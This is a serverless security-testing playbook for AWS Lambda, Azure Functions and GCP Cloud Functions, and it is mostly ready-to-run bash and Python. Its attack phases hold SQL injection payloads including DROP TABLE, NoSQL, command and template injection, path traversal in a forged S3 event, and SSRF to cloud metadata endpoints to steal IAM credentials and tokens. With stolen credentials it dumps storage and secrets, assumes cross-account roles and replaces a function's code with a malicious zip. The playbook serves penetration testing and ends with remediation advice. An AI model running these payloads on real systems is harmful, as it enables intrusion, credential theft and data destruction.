# Serverless Security Testing — AWS Lambda, Azure Functions, GCP Cloud Functions

Comprehensive security testing methodology for serverless compute platforms covering endpoint identification, cold-start timing attacks, event injection, environment variable leakage, and permission boundary testing.

## Overview

Serverless architectures (AWS Lambda, Azure Functions, GCP Cloud Functions) shift infrastructure management to cloud providers but introduce unique security challenges. Functions are triggered by events (HTTP, queues, storage), run in ephemeral containers, and often carry over-permissioned IAM roles. Misconfigurations in API gateways, function policies, and event sources can expose sensitive data, enable injection attacks, and allow lateral movement across cloud services. This playbook covers testing techniques applicable across all three major providers.

## Prerequisites

- Kali Linux or equivalent pentest distribution
- Tools: `curl`, `nmap`, `httpx`, `nuclei`, `aws` CLI, `az` CLI, `gcloud` CLI, `ffuf`, `jq`
- Python 3 with `boto3`, `requests` libraries
- Cloud provider credentials (if testing authenticated surfaces)
- Output directory prepared:

```bash
TARGET="target.com"
mkdir -p /workspace/output/TARGET_serverless_security
OUTDIR="/workspace/output/TARGET_serverless_security"
```

---

## Phase 1: Identify Serverless Endpoints

```bash
# Detect AWS API Gateway endpoints
# Pattern: https://{id}.execute-api.{region}.amazonaws.com/{stage}
curl -s -I "https://$TARGET/" | grep -i "x-amzn\|x-amz\|api-gateway\|lambda" | \
  tee "$OUTDIR/aws_headers.txt"

# Detect Azure Functions
# Pattern: https://{appname}.azurewebsites.net/api/{function}
curl -s -I "https://$TARGET/" | grep -i "x-azure\|x-ms-\|azure" | \
  tee "$OUTDIR/azure_headers.txt"

# Detect GCP Cloud Functions
# Pattern: https://{region}-{project}.cloudfunctions.net/{function}
curl -s -I "https://$TARGET/" | grep -i "x-cloud-trace\|function-execution-id\|x-google" | \
  tee "$OUTDIR/gcp_headers.txt"

# Enumerate serverless function paths via fuzzing
SERVERLESS_WORDLIST=(
  "/api/hello" "/api/health" "/api/status" "/api/version" "/api/debug"
  "/api/users" "/api/auth" "/api/login" "/api/webhook" "/api/callback"
  "/api/process" "/api/upload" "/api/download" "/api/export" "/api/import"
  "/prod" "/dev" "/staging" "/test" "/v1" "/v2"
)
for path in "${SERVERLESS_WORDLIST[@]}"; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path" --connect-timeout 5)
  [ "$RESP" != "000" ] && [ "$RESP" != "403" ] && \
    echo "$path → $RESP" | tee -a "$OUTDIR/endpoint_enum.txt"
done

# Deeper fuzzing with ffuf
ffuf -u "https://$TARGET/api/FUZZ" -w /usr/share/wordlists/dirb/common.txt \
  -mc 200,201,204,301,302,401,500 -o "$OUTDIR/ffuf_api.json" -of json 2>/dev/null

# Check for exposed API documentation
for doc_path in "/swagger.json" "/openapi.json" "/api-docs" "/swagger-ui" \
                 "/.well-known/openapi.json" "/api/swagger.json"; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$doc_path")
  [ "$RESP" = "200" ] && echo "[EXPOSED] API docs at $doc_path" | tee -a "$OUTDIR/findings.txt"
done
```

---

## Phase 2: Cold-Start Timing Attacks

```bash
# Serverless functions have a cold-start delay when not recently invoked.
# This reveals internal architecture and can be used for timing-based attacks.

# Measure cold-start vs warm-start response times
echo "=== Cold-Start Timing Analysis ===" > "$OUTDIR/coldstart_timing.txt"

# First request after idle period (likely cold start)
sleep 300  # wait 5 minutes for function to go cold
TIME_COLD=$(curl -s -o /dev/null -w "%{time_total}" "https://$TARGET/api/health")
echo "Cold start: ${TIME_COLD}s" | tee -a "$OUTDIR/coldstart_timing.txt"

# Subsequent requests (warm)
for i in $(seq 1 10); do
  TIME_WARM=$(curl -s -o /dev/null -w "%{time_total}" "https://$TARGET/api/health")
  echo "Warm request $i: ${TIME_WARM}s" | tee -a "$OUTDIR/coldstart_timing.txt"
  sleep 1
done

# Use timing differences to fingerprint the runtime
python3 << 'PYEOF'
import requests, time, statistics

url = "https://TARGET_REPLACE/api/health"
timings = []

for i in range(20):
    start = time.time()
    try:
        r = requests.get(url, timeout=30)
        elapsed = time.time() - start
        timings.append(elapsed)
        print(f"Request {i+1}: {elapsed:.3f}s (HTTP {r.status_code})")
    except Exception as e:
        print(f"Request {i+1}: ERROR - {e}")
    time.sleep(0.5)

if timings:
    print(f"\nMean: {statistics.mean(timings):.3f}s")
    print(f"Median: {statistics.median(timings):.3f}s")
    print(f"Stdev: {statistics.stdev(timings):.3f}s")
    print(f"Max: {max(timings):.3f}s (likely cold start)")
    print(f"Min: {min(timings):.3f}s (warm)")
PYEOF

# Abuse cold-start for race conditions
# Simultaneously invoke a function to test for parallel execution issues
for i in $(seq 1 20); do
  curl -s -o /dev/null -w "Request $i: %{time_total}s\n" \
    "https://$TARGET/api/process?action=transfer&amount=100" &
done
wait
```

---

## Phase 3: Event Injection

```bash
# Serverless functions are triggered by events — inject malicious payloads

# Test for SQL injection via event parameters
SQLI_PAYLOADS=(
  "' OR 1=1--"
  "'; DROP TABLE users;--"
  "1 UNION SELECT null,username,password FROM users--"
)
for payload in "${SQLI_PAYLOADS[@]}"; do
  curl -s -X POST "https://$TARGET/api/users" \
    -H "Content-Type: application/json" \
    -d "{\"id\": \"$payload\"}" | tee -a "$OUTDIR/sqli_test.txt"
done

# Test for NoSQL injection (common with DynamoDB/Cosmos/Firestore)
curl -s -X POST "https://$TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":{"$gt":""},"password":{"$gt":""}}' | tee "$OUTDIR/nosql_inject.txt"

curl -s -X POST "https://$TARGET/api/search" \
  -H "Content-Type: application/json" \
  -d '{"filter":{"$where":"sleep(5000)"}}' | tee -a "$OUTDIR/nosql_inject.txt"

# Test for command injection via event fields
CMD_PAYLOADS=(
  "; id"
  "| cat /etc/passwd"
  "\$(whoami)"
  "\`id\`"
  "{{7*7}}"
)
for payload in "${CMD_PAYLOADS[@]}"; do
  curl -s -X POST "https://$TARGET/api/process" \
    -H "Content-Type: application/json" \
    -d "{\"filename\": \"test${payload}\"}" | tee -a "$OUTDIR/cmdi_test.txt"
done

# SSTI via event data (Jinja2, Pug, etc.)
curl -s -X POST "https://$TARGET/api/render" \
  -H "Content-Type: application/json" \
  -d '{"template":"{{config.__class__.__init__.__globals__[\"os\"].popen(\"id\").read()}}"}' \
  | tee "$OUTDIR/ssti_test.txt"

# S3 event injection — trigger function with crafted S3 event
curl -s -X POST "https://$TARGET/api/webhook" \
  -H "Content-Type: application/json" \
  -d '{
    "Records": [{
      "eventSource": "aws:s3",
      "s3": {
        "bucket": {"name": "attacker-bucket"},
        "object": {"key": "../../etc/passwd"}
      }
    }]
  }' | tee "$OUTDIR/s3_event_inject.txt"
```

---

## Phase 4: Environment Variable Leakage

```bash
# Serverless functions store secrets in environment variables — attempt to leak them

# Test for debug/verbose error modes that dump environment
curl -s -X POST "https://$TARGET/api/process" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"DEBUG":"*"}}' | tee "$OUTDIR/env_debug.txt"

# Trigger errors that may expose env vars in stack traces
curl -s -X POST "https://$TARGET/api/process" \
  -H "Content-Type: application/json" \
  -d 'INVALID_JSON{{{' | tee "$OUTDIR/env_error.txt"

curl -s -X POST "https://$TARGET/api/process" \
  -H "Content-Type: application/json" \
  -d '{"type":"__proto__","constructor":{"prototype":{"env":true}}}' \
  | tee -a "$OUTDIR/env_proto.txt"

# SSRF to AWS metadata endpoint (Lambda IMDSv1)
curl -s -X POST "https://$TARGET/api/fetch" \
  -H "Content-Type: application/json" \
  -d '{"url":"http://169.254.169.254/latest/meta-data/"}' | tee "$OUTDIR/imds_meta.txt"

# AWS Lambda-specific credential endpoint
curl -s -X POST "https://$TARGET/api/fetch" \
  -H "Content-Type: application/json" \
  -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}' \
  | tee "$OUTDIR/imds_creds.txt"

# Lambda runtime API (accessible from within the function)
# If you have code execution inside the function:
# curl http://localhost:9001/2018-06-01/runtime/invocation/next
# env | grep AWS_ | sort

# Azure Functions environment leak
curl -s "https://$TARGET/api/debug?env=true" | tee "$OUTDIR/azure_env.txt"
curl -s "https://$TARGET/api/.env" | tee -a "$OUTDIR/azure_env.txt"

# GCP metadata server
curl -s -X POST "https://$TARGET/api/fetch" \
  -H "Content-Type: application/json" \
  -d '{"url":"http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token","headers":{"Metadata-Flavor":"Google"}}' \
  | tee "$OUTDIR/gcp_token.txt"

# Search for leaked keys in responses
grep -riE 'AKIA[A-Z0-9]{16}|AWS_SECRET|AZURE_|GOOGLE_|DB_PASSWORD|API_KEY|JWT_SECRET' \
  "$OUTDIR"/*.txt | tee "$OUTDIR/leaked_secrets.txt"
```

---

## Phase 5: Permission Boundary Testing

```bash
# Test what the function's IAM role can access

# If SSRF yielded AWS credentials, use them to enumerate permissions
export AWS_ACCESS_KEY_ID="LEAKED_KEY_ID"
export AWS_SECRET_ACCESS_KEY="LEAKED_SECRET_KEY"
export AWS_SESSION_TOKEN="LEAKED_SESSION_TOKEN"

# Enumerate IAM identity
aws sts get-caller-identity | jq . | tee "$OUTDIR/iam_identity.json"

# Test S3 access
aws s3 ls 2>&1 | tee "$OUTDIR/s3_list.txt"
aws s3 ls s3:// --recursive 2>&1 | head -100 >> "$OUTDIR/s3_list.txt"

# Test DynamoDB access
aws dynamodb list-tables | jq . | tee "$OUTDIR/dynamodb_tables.json"
for table in $(aws dynamodb list-tables | jq -r '.TableNames[]'); do
  aws dynamodb scan --table-name "$table" --max-items 5 >> "$OUTDIR/dynamodb_data.json"
done

# Test Secrets Manager / SSM Parameter Store
aws secretsmanager list-secrets | jq . | tee "$OUTDIR/secrets_list.json"
aws ssm describe-parameters | jq . | tee "$OUTDIR/ssm_params.json"

# Attempt privilege escalation by invoking other functions
aws lambda list-functions | jq -r '.Functions[].FunctionName' | tee "$OUTDIR/lambda_list.txt"
for func in $(cat "$OUTDIR/lambda_list.txt"); do
  aws lambda get-function --function-name "$func" | jq '{FunctionName, Role, Environment}' \
    >> "$OUTDIR/lambda_configs.json"
done

# Test for cross-account access
aws sts assume-role --role-arn "arn:aws:iam::ACCOUNT_ID:role/CrossAccountRole" \
  --role-session-name "pentest" 2>&1 | tee "$OUTDIR/cross_account.txt"

# Attempt to modify the function's own code (self-mutation)
aws lambda update-function-code --function-name "target-function" \
  --zip-file fileb://malicious.zip 2>&1 | tee "$OUTDIR/self_mutation.txt"

# Azure: enumerate function app settings
az functionapp config appsettings list --name "target-app" --resource-group "rg" \
  2>&1 | tee "$OUTDIR/azure_settings.json"

# GCP: enumerate function details
gcloud functions list 2>&1 | tee "$OUTDIR/gcp_functions.txt"
gcloud functions describe "target-function" --region us-central1 2>&1 \
  | tee "$OUTDIR/gcp_function_detail.txt"
```

---

## Report Template

```
## Serverless Security Assessment — $TARGET

### Executive Summary
[Summary of serverless attack surface, data exposure risks, and privilege escalation paths]

### Findings

| # | Finding                               | Severity | Evidence File            |
|---|---------------------------------------|----------|--------------------------|
| 1 | API Gateway exposes debug endpoints   | Medium   | endpoint_enum.txt        |
| 2 | Cold-start timing reveals infra info  | Low      | coldstart_timing.txt     |
| 3 | NoSQL injection in login function     | Critical | nosql_inject.txt         |
| 4 | SSRF to IMDS leaks IAM credentials    | Critical | imds_creds.txt           |
| 5 | Over-permissioned Lambda role         | High     | s3_list.txt              |
| 6 | Secrets in environment variables      | High     | leaked_secrets.txt       |
| 7 | Cross-account role assumption         | Critical | cross_account.txt        |

### Remediation
1. Use IMDSv2 with hop limit of 1 to prevent SSRF to metadata endpoints
2. Apply least-privilege IAM policies — restrict to specific resources and actions
3. Use AWS Secrets Manager or Parameter Store instead of environment variables for secrets
4. Implement input validation and parameterized queries for all event data
5. Enable API Gateway request validation and WAF rules
6. Set concurrency limits to prevent abuse and cost explosion
7. Enable function-level logging and alerting for anomalous invocations
8. Use VPC-attached Lambda functions with security groups for network isolation
```

## Pro Tips

1. **IMDS is the #1 serverless vulnerability** — SSRF to `169.254.169.254` yields temporary IAM credentials with the function's full permissions
2. **Environment variables** are visible in CloudWatch logs, X-Ray traces, and error responses — never store plaintext secrets
3. **Cold-start timing** reveals whether a function is Node.js (~200ms), Python (~400ms), Java (~2s), or .NET (~1s)
4. **Event injection** is the serverless equivalent of SQL injection — untrusted event data flows into database queries, OS commands, and templates
5. **Lambda roles** are often copied from examples and carry `s3:*`, `dynamodb:*`, or even `iam:*` permissions
6. **Batch invoke 100 functions simultaneously** to test for race conditions in stateless architectures
